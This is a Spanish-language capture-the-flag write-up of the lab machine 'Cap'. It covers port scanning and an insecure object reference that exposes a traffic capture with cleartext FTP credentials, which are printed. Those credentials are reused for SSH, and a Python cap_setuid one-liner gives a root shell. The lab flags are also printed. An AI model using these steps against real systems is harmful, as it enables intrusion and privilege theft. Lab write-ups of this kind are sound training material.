# Cap

**Dificultad:** Fácil

***

### Reconocimiento

Se comprobó conectividad con la máquina objetivo y se enumeraron los puertos TCP expuestos.

```bash
ping -c 1 10.129.164.83
```

```bash
sudo nmap -p- -sS --open --min-rate 1000 -n -vvv -Pn 10.129.164.83 -oG allPorts
```

El escaneo completo reveló los puertos `21/tcp` FTP, `22/tcp` SSH y `80/tcp` HTTP. A continuación se identificaron versiones y servicios.

```bash
sudo nmap -sVC -p21,22,80 10.129.164.83 -oN targeted
```

Los resultados mostraron `vsftpd 3.0.3`, `OpenSSH 8.2p1 Ubuntu` y un servidor HTTP `Gunicorn` con título `Security Dashboard`.

```bash
whatweb http://10.129.164.83
```

La aplicación web usa Bootstrap, jQuery y se presenta como un panel de seguridad. Se realizó enumeración de contenido web filtrando la respuesta por defecto.

```bash
ffuf -c -u http://10.129.164.83/FUZZ -w /usr/share/wordlists/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-lowercase-2.3-medium.txt -fs 19386
```

Se identificaron recursos relevantes: `data`, `ip`, `netstat` y `capture`. El recurso `capture` redirigía y estaba relacionado con la consulta de capturas de tráfico.

### Explotación

Se comprobó que el endpoint `/download/1` entregaba un archivo PCAP.

```bash
wget 'http://10.129.164.83/download/1' -O 1.pcap
file 1.pcap
```

El archivo se identificó como una captura `pcap`. El identificador del recurso era manipulable; al cambiar el ID de `1` a `0` se obtuvo una captura previa que no debería estar disponible para el usuario.

```bash
wget 'http://10.129.164.83/download/0' -O 0.pcap
```

Al analizar la captura con Wireshark se localizó tráfico FTP con credenciales en texto claro:

```
Usuario: nathan
Contraseña: Buck3tH4TF0RM3!
```

Con esas credenciales se accedió al servicio FTP.

```bash
ftp 10.129.164.83
```

Dentro de la sesión FTP se listó el directorio y se descargó la flag de usuario.

```
Name: nathan
Password: Buck3tH4TF0RM3!
ls
get user.txt
bye
```

```bash
cat user.txt
```

```
af252815b1057f2d4eae2ce1df138040
```

Se verificó que las mismas credenciales estaban reutilizadas en SSH.

```bash
ssh nathan@10.129.164.83
```

Tras autenticarse como `nathan`, se confirmó el contexto de usuario.

```bash
whoami
id
```

### Escalada de privilegios

Se enumeró el sistema desde la sesión SSH para identificar la versión y posibles vectores de escalada.

```bash
uname -a
lsb_release -a
```

El sistema corresponde a Ubuntu 20.04.2 LTS. A continuación se enumeraron las Linux Capabilities asignadas a binarios.

```bash
getcap -r / 2>/dev/null
```

El resultado relevante fue:

```
/usr/bin/python3.8 = cap_setuid,cap_net_bind_service+eip
```

La capability `cap_setuid` permite que el proceso realice llamadas `setuid()` arbitrarias. Al estar asignada al intérprete Python, es posible ejecutar código que cambie el UID efectivo a `0` y lance una shell con privilegios de root.

```bash
python3 -c 'import os; os.setuid(0); os.execl("/bin/sh", "sh")'
```

Se confirmó el acceso como root y se leyó la flag final.

```bash
whoami
root
cat /root/root.txt
```

```
9a54978b375895d70413e426b6d90a5e
```
